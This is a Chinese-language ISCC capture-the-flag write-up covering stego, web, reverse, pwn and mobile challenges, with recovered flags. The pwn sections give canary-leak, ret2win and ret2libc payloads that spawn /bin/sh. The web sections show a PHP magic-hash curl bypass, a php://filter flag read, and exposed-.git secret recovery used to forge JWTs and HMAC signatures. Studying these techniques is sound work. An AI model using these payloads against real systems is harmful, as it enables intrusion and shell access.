# Misc1 双校区来信

解压附件`attachment-51.zip`，得到两个文件`shnu.jpg`、`campus_broadcast.wav`

题目提示里说：

```
别只看图，广播更重要；找到顺序，口令自然会出现。
```

所以先分析音频 `campus_broadcast.wav`，听音频没有得到有效信息，查看频谱图，可以看到一串隐藏字符：

```
H D B X Q S D X
```

对应海报正面的校训：“厚德博学 求是笃行”

查看图片元数据，发现里面有 RAR 文件头

可以提取出隐藏的 RAR 文件，但是需要密码，使用刚才得到的字符串：hdbxqsdx，unrar 解压文件

解出的文件是 8 个分片：

```text
campus_fragments/hou
campus_fragments/de
campus_fragments/bo
campus_fragments/xue
campus_fragments/qiu
campus_fragments/shi
campus_fragments/du
campus_fragments/xing
```

查看分片内容：

```text
hou:  wE3r
de:   T5yU
bo:   7iO9
xue:  pL0k
qiu:  J2hG
shi:  4fD
du:   6sA
xing: 8qQ
```

按顺序拼接得到flag：

```text
ISCC{wE3rT5yU7iO9pL0kJ2hG4fD6sA8qQ}
```

# Misc2 镜厅中的回响

附件解压时提示需要密码，但题目没有给明确密码。
因此先考虑 ZIP 伪加密，清除 ZIP 本地文件头和中央目录文件头中的加密标志位：

```
data[j + 6] &= 0xFE
data[j + 8] &= 0xFE
```

修复后即可正常解压，得到：

```
task.mp4
```

视频画面中没有看出有效信息，对音频进行分析，发现它使用的是回声隐写。

把音频按固定窗口切分，然后比较两个延迟位置的倒谱峰值：

```
延迟 100 → 表示 0
延迟 130 → 表示 1
```

这样可以恢复出一串二进制比特流，将恢复出的 bit 每 8 位转成一个 ASCII 字符，得到的内容只包含：. - 空格 /，是一串摩斯码。

```
-.. -.... .-.. .. -....- --... .-.-.- -...- .-- .---- - -.--.- -.-. .- -.-.
```

继续将摩斯码解码为英文字符串

```
D6LI-7.=W1T)CAC
```

但并不是最终 flag

经过 Atbash 密码 解密得到最终flag：

```
ISCC{W6OR-7.=D1G)XZX}
```

# Web1 消失的密钥

题目提示系统对 `Key` 敏感，测试发现后端会对输入中的 `key` 做一次性替换过滤。因此构造重叠字符串：

```
kkeyey
```

从而绕过过滤。

服务端提示缺少 POST 数据结构 `a`，说明后端不是检查普通字符串，而是在访问：

```
$_POST['a']['key']
```

因此需要提交 PHP 数组格式参数：

```
a[key]=1337
```

后端进入哈希校验阶段，通常是：

```
if(md5($a) == md5($b))
```

这里使用的是弱比较 `==`，PHP 会把形如：

```
0e123456...
```

的字符串当作科学计数法数字 0 处理。

因此选用经典 MD5 魔术哈希：

```
QNKCDZO
240610708
```

它们的 MD5 分别为：

```
0e830400451993494058024219903391
0e462097431906509019562988736854
```

虽然字符串不同，但弱比较时：

```
"0e..." == "0e..."   → true
```

从而绕过哈希校验。

综上得到 Payload：

```
curl -X POST "http://39.105.213.28:12601/?step1=kkeyey&a=QNKCDZO&b=240610708" \
-d "a[key]=1337"
```

最终得到flag：

```
ISCC{4bkW3GDhjHPzxVMp5Ac7bzhUW}
```

# Reverse1 where's bunny

题目附件为

```text
Where's bunny.exe
```

程序运行后要求输入 flag：

用逆向软件打开，使用 strings 搜索，可以看到以下关键内容：

```text
Enter Flag:
Flag must start with 'ISCC{'and end with'}'
Flag must start with 'ISCC{'
D4BB5EF2AF2AE849607A3D0B78CCF17071C5851C10551C52
Congratulations! Flag is correct!
Flag is incorrect!
```

其中目标密文为：

```text
D4BB5EF2AF2AE849607A3D0B78CCF17071C5851C10551C52
```

密文长度为 48 个 hex 字符，即 24 字节。后续加密分组长度为 8 字节，所以正好是 3 个加密块。

程序首先检查输入是否满足：ISCC{...}

真正参与加密的是大括号中的内容，也就是：

```python
inner = flag[5:-1]
```

随后程序会生成 4 个加密 key。key 是通过一个 “找兔子洞” 的小游戏逻辑得到。

程序中有一个 10 元素整数数组：

```python
NUMS = [5, 344, 13, 21, 34, 55, 89, 144, 233, 377]
```

然后模拟 10 个洞，迭代 1000 次，每次根据当前计数标记一个洞为淘汰。还存活的洞下标为：

```python
[1, 3, 6, 8]
```

所以从 `NUMS` 中取出的 4 个 key 为：

```python
keys = [
    str(NUMS[1]),
    str(NUMS[3]),
    str(NUMS[6]),
    str(NUMS[8]),
]
```

即：

```text
['344', '21', '89', '233']
```

设输入中间部分为 `inner`，程序的加密流程如下：

```text
inner
 -> RC4(key='344')
 -> byte-wise XOR(key='21')
 -> byte-wise ADD(key='89')
 -> PKCS#7 padding 到 8 字节倍数
 -> TEA/XTEA 风格 32 轮分组加密，key = sha256('233') 前 16 字节
 -> 转大写 hex
 -> 与内置密文比较
```

其中 TEA/XTEA 部分的 key 生成方式为：

```python
xtea_key = sha256(b"233").digest()[:16]
```

再按小端序分成 4 个 32 位整数作为分组加密 key。

需要注意的是，程序里虽然可以按 XTEA 思路识别，但轮函数更接近 TEA：

```text
((v << 4) + k) ^ (v + sum) ^ ((v >> 5) + k)
```

解题时只要严格还原程序轮函数即可。

因为目标密文和 4 个 key 都可以从程序中恢复，所以不需要爆破，直接把加密流程反过来即可：

```text
内置 hex 密文
 -> hex 转 bytes
 -> TEA/XTEA 解密
 -> 去除 PKCS#7 padding
 -> byte-wise SUB(key='89')
 -> byte-wise XOR(key='21')
 -> RC4(key='344')
 -> 得到 inner
```

最后再拼回：

```python
flag = "ISCC{" + inner + "}"
```

目标密文的提取方式：

```python
pat = re.compile(rb"\x30\x00\x00\x00([0-9A-F]{48})\x00")
```

这里 `0x30` 是十进制 48，对应密文字符串长度。若该模式失败，再搜索被 `\x00` 包围的 48 位大写 hex 字符串。

`NUMS` 数组的提取方式是扫描栈初始化指令：

```asm
mov dword ptr [esp+off], imm32
```

脚本支持两种常见编码：

```text
C7 84 24 <disp32> <imm32>
C7 44 24 <disp8>  <imm32>
```

找到 10 个连续 4 字节步进的立即数后，就可以恢复：

```text
[5, 344, 13, 21, 34, 55, 89, 144, 233, 377]
```

幸存洞模拟：

```python
def find_survivors(num_holes=10, max_iter=1000):
    holes = [1] * num_holes
    ecx = 0
    esi = 1
    while True:
        idx = ecx % num_holes
        ecx = idx + esi + 1
        esi += 1
        holes[idx] = 0
        if not (esi < max_iter):
            break
    return [i for i, alive in enumerate(holes) if alive]
```

逆向解密主流程：

```python
def decrypt_target(target_hex, keys):
    cipher = bytes.fromhex(target_hex)
    xtea_key = sha256(keys[3].encode()).digest()[:16]
    key_words = [
        int.from_bytes(xtea_key[i:i + 4], "little")
        for i in range(0, 16, 4)
    ]

    pt = b"".join(
        xtea_decrypt_block(cipher[i:i + 8], key_words)
        for i in range(0, len(cipher), 8)
    )

    pad = pt[-1]
    stage3 = pt[:-pad]

    add_key = keys[2].encode()
    stage2 = bytes((b - add_key[i % len(add_key)]) & 0xff for i, b in enumerate(stage3))

    xor_key = keys[1].encode()
    stage1 = bytes(b ^ xor_key[i % len(xor_key)] for i, b in enumerate(stage2))

    return rc4(stage1, keys[0].encode()).decode("latin1")
```

求解脚本为：

运行求解脚本，输出：

```text
[+] binary         : D:\code\python\isccCTF\reverse1\Where's bunny.exe
[+] target hex     : D4BB5EF2AF2AE849607A3D0B78CCF17071C5851C10551C52
[+] NUMS           : [5, 344, 13, 21, 34, 55, 89, 144, 233, 377]
[+] survivors      : [1, 3, 6, 8]
[+] cipher keys    : ['344', '21', '89', '233']
[+] round-trip OK  : D4BB5EF2AF2AE849607A3D0B78CCF17071C5851C10551C52
[+] flag           : ISCC{ilwhutyaIrsdueoleaIoylc}
```

最终 flag：

```text
ISCC{ilwhutyaIrsdueoleaIoylc}
```

# Pwn1 stack

题目附件attachment-5，远程地址为：39.96.193.120:10018

已知保护：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
```

关键地址：

```text
vuln     = 0x08049221
main     = 0x0804927e
getshell = 0x080491c6
```

`getshell()` 内部调用 `system("/bin/sh")`，所以不需要 shellcode。

`vuln()` 的关键逻辑如下：

```asm
sub    esp,0x78
mov    eax,gs:0x14
mov    DWORD PTR [ebp-0xc],eax
mov    DWORD PTR [ebp-0x74],0x0

loop:
push   0x200
lea    eax,[ebp-0x70]
push   eax
push   0x0
call   read@plt

lea    eax,[ebp-0x70]
push   eax
call   printf@plt

add    DWORD PTR [ebp-0x74],0x1
cmp    DWORD PTR [ebp-0x74],0x1
jle    loop
```

程序循环两次：

1. 每次 `read(0, buf, 0x200)`，而 `buf` 位于 `ebp-0x70`，存在栈溢出。
2. 每次 `printf(buf)`，用户输入被当作格式字符串，存在格式化字符串漏洞。
3. 第一次输入不要覆盖 canary，只用格式化字符串泄露 canary。
4. 第二次输入恢复正确 canary，再覆盖返回地址为 `getshell()`。

栈布局：

```text
buf          = ebp - 0x70
canary       = ebp - 0x0c
saved ebp    = ebp
return addr  = ebp + 0x04
```

偏移计算：

```text
buf 到 canary = 0x70 - 0x0c = 0x64
canary 后到返回地址 = 0x0c
```

格式化字符串参数位置：

`printf(buf)` 调用前有：

```asm
sub esp, 0xc
push buf
call printf
```

进入 `printf` 后，变参读取位置从调用者栈上 `ebp-0x84` 附近开始。canary 在 `ebp-0x0c`：

```text
(0x84 - 0x0c) / 4 + 1 = 31
```

所以用 `%31$p` 泄露 canary。

编写脚本 `pwn1.py` 并运行

核心 payload：

```python
leak_payload = b"CANARY=%31$p|EBP=%34$p|RET=%35$p\x00"

payload = (
    b"A" * 0x64
    + p32(canary)
    + b"B" * 0x0c
    + p32(0x080491c6)
)
```

得到flag：

```
ISCC{dd36cb22-2ae5-42f2-af9f-35b1ce11b996}
```

# Pwn2 permission

程序中存在两处关键漏洞。

第一处是格式化字符串漏洞，程序会直接将用户输入传入 `printf`，因此可以通过格式化字符串读取栈上内容，甚至配合 `%n` 修改内存。

第二处是栈溢出漏洞，后续输入处可以覆盖返回地址，因此可以构造 ROP/ret2libc 控制程序执行流。

```
OFFSET = 0x94
```

说明从输入缓冲区到返回地址的距离为 `0x94` 字节。

构造了如下 payload：

```
p32(elf.got["read"])
+ p32(elf.symbols["target_val"])
+ b"%4$.4s%1$249x%5$hhn"
```

前 8 字节分别放入：

```
read@got
target_val
```

%4$.4s 表示把第 4 个参数当作字符串地址读取 4 字节。由于第 4 个参数对应 `read@got`，因此可以泄露 `read` 在 libc 中的真实地址。

```
%1$249x%5$hhn
```

`%hhn` 可以向指定地址写入 1 字节。

前面 payload 中放入了：

```
p32(elf.symbols["target_val"])
```

因此这里会向 `target_val` 写入一个字节，使其满足程序后续判断，从而进入下一阶段输入。

泄露出 `read` 的真实地址后，根据远程环境 libc 偏移计算 libc 基址。

EXP 中使用的是 Ubuntu 20.04 i386 libc 2.31 的偏移：

```
READ_OFF   = 0x000F0790
SYSTEM_OFF = 0x00041360
BINSH_OFF  = 0x0018C363
```

计算方式为：

```
libc_base = read_leak - READ_OFF
system_addr = libc_base + SYSTEM_OFF
binsh_addr = libc_base + BINSH_OFF
```

得到：system 地址、/bin/sh 字符串地址

后续程序再次读取用户输入，此处存在栈溢出。

构造 payload：

```
flat(
    b"A" * OFFSET,
    system_addr,
    0xDEADBEEF,
    binsh_addr,
    word_size=32,
)
```

32 位函数调用约定中，栈布局为：

```
padding
system_addr
return_addr
binsh_addr
```

程序返回时会跳转到：

```
system("/bin/sh")
```

其中：

```
0xDEADBEEF
```

只是 system 返回后的占位地址。

成功 getshell 后，搜索并读取 flag，运行脚本得到：

```
ISCC{4efbf27f-4a2b-4ac1-98cf-ab5397dcae5b}
```

# Web2 JSON Beautifier

通过读取源码发现：

beautify.php

支持 `data_uri` 模式，可将任意内容写入临时 `.tmp` 文件：

```
file_put_contents($tmpFile, $decoded)
```

preview.php

读取 `.tmp` 文件时：

```
$content = file_get_contents($real)
```

若内容是 URI Scheme，则再次执行：

```
file_get_contents($line)
```

即：临时文件内容会被当作文件流再次读取

程序限制：resource 必须为 /secret/flag

并禁用了：http / https / ftp / phar / expect

但未禁用：php://filter

因此可构造：

```
php://filter/read=convert.base64-encode/resource=/secret/flag
```

实现：读取 flag 并 base64 编码输出

写入恶意临时文件

```
{
  "data": "data:text/plain;base64,cGhwOi8vZmlsdGVyL3JlYWQ9Y29udmVydC5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9zZWNyZXQvZmxhZw==",
  "preview_type": "data_uri"
}
```

实际写入内容为：

```
php://filter/read=convert.base64-encode/resource=/secret/flag
```

访问预览接口触发读取

```
GET /api/preview.php?file=preview_xxx.tmp
```

返回：

```
SVNDQ3tCVlptWkY2YnZteGhLVFk0Mm1LaH0K
```

Base64 解码，得到：

```
ISCC{BVZmZF6bvmxhKTY42mKh}
```

# Web3 夜班审计台

访问题目页面后发现是一个“审计查询页”，前端只能进行一些普通查询，接口返回内容也只是模板化文本，没有明显注入点。

检查前端 JS 文件时发现存在提示：

```
/.git/HEAD
```

访问：

```
http://39.105.213.28:49106/.git/HEAD
```

返回：

```
ref: refs/heads/main
```

继续访问：

```
/.git/refs/heads/main
```

得到最新 commit hash。

说明服务器错误暴露了整个 Git 仓库。

通过下载 `.git/objects` 中的对象，解析 commit / tree / blob，恢复源码。

恢复后重点文件：

```
legacy_probe_stub.py
```

并进一步查看：

```
最新 commit
父 commit
```

因为题目通常会把“敏感信息删掉但 Git 历史仍可恢复”。

当前版本源码泄露：

```
DEFAULT_AUDITOR = ("xxx", "xxx")
INTERNAL_DEV_SECRET = "..."
```

得到：

```
审计员默认账号密码
JWT 签名密钥
```

历史版本源码泄露：

```
SERVER_SECRET = "..."
AUDIT_NODE = "..."
```

得到：

```
节点签名密钥
节点 ID
```

使用泄露的账号密码正常登录：

```
/login
```

服务器返回 Cookie：

```
audit_token=JWT
```

解析 JWT Payload：

```
{
  "sub": "...",
  "role": "...",
  "iat": ...,
  "exp": ...,
  "iss": "夜班审计台"
}
```

确认系统使用：

```
HS256 JWT
```

使用泄露的：

```
INTERNAL_DEV_SECRET
```

重新签发 JWT：

```
{
  "sub": username,
  "role": "auditor",
  "iat": now,
  "exp": now+1800,
  "iss": "夜班审计台"
}
```

生成：

```
audit_token=forged_jwt
```

从普通用户提升为：

```
auditor
```

访问审计接口：

```
/auditor/nodes
```

发现其要求提交：

```
node_id
ts
sign
```

源码显示签名算法：

```
sign = HMAC_SHA256(
    SERVER_SECRET,
    f"{node_id}:{ts}"
)
```

因此利用泄露的：

```
SERVER_SECRET
AUDIT_NODE
```

即可伪造合法签名。

发送：

```
POST /auditor/nodes
Cookie: audit_token=forged_jwt

node_id=...
ts=...
sign=...
```

服务器返回：

```
ISCC{dcDEwhPp5cQU86X757Vr}
```

# Mobile1 代号：暗箱解密行动

附件提供一个 APK，安装运行后要求输入一串 Key 才能解密 flag。

静态分析发现 APK 内存在：

```
assets/data.bin
assets/flag.enc
libscm_native.so
classes.dex
```

说明 flag 被加密存储，需要逆向还原完整密钥。

Dex 中存在双 SHA256 校验：

```
sha256(sha256(p1))
```

逆向 / 爆破后得到：

```
p1 = CT.=6`
```

Java 层对 p2 做：

```
FNV-1a 24bit Hash
Atbash
ROR / XOR 混淆
```

脚本逆推出目标 Fold 值：

```
p2_fold = part2_p2_fold_target(p1)
```

再通过 meet-in-the-middle 爆破满足：

```
fold(p2)=target
xor(p2)=指定值
```

恢复 p2。

`assets/data.bin` 中存储经过异或混淆的 24bit 数据：

```
decoded = raw ^ 0xDEADBE
```

其中包含：

```
p3 的 fold / xor 约束
```

枚举满足约束的 ASCII6 即可恢复 p3。

Native 层使用：

```
Base64 字母表偏移
+ Seed 混淆
```

根据：p1/p2/p3

计算 seed 后反推出：p4

Native 中保存了：

```
SHA256(Key)
```

因此枚举出的候选 Key 需满足：

```
sha256(key) == pin
```

从而确定唯一正确解。

使用完整 Key 解密：

```
flag = rc4(flag.enc, key)
```

得到最终 Flag

```
ISCC{294d953198b334e21a9bf8edd4955ca19f93cc19d3dd9fa05ac1b75fd6662a5d}

p1 = CT.=6`
p2 = HhpePe
p3 = FVpCmN
p4 = C0DE!!
key = CT.=6`HhpePeFVpCmNC0DE!!
checked = 382247
```

# Mobile2 迷雾验证

APK 中 `assets/bin.data` 为 AES 加密数据。

Java 层写死：

```
AES_KEY = "1234567890abcdef"
AES_IV  = "abcdef1234567890"
```

使用：

```
AES-CBC + PKCS7
```

解密得到：

```
b64_key
```

该 key 用于生成自定义 Base64 表。

分析：

```
libmobile01.so
```

发现 Native 导出函数：

```
get_rc4_key()
get_xor_key()
```

但 key 被拆散存储在 `.rodata` 中。

读取：

```
3段字符串碎片
```

逆序拼接：

```
rc4_key = fragment1 + fragment2 + fragment3
rc4_key = rc4_key[::-1]
```

Native 中：

```
碎片重排后每字节减1
```

恢复：

```
xor_key = bytes((byte - 1) & 0xFF for byte in xor_source)
```

在 SO 中匹配：

```
7位Base64字符 + 22位Hex
```

得到完整目标字符串：

```
target
```

拆分为：

```
b64_part = target[:7]
rc4_part = target[7:19]
xor_part = target[19:29]
```

```
shift = sum(b64_key) & 0x3F
```

构造偏移 Base64 表：

```
自定义 Base64 字母表
```

再解码：

```
b64_part → 明文前5字节
```

使用恢复出的：

```
rc4_key
```

解密：

```
rc4_part → 明文中间6字节
```

使用：

```
xor_key
```

循环异或：

```
xor_part → 明文后半段
```

将三段明文拼接：

```
inner = part1 + part2 + part3
```

最终：

```
ISCC{CTa!eUh"{rv$JE|Y}
```

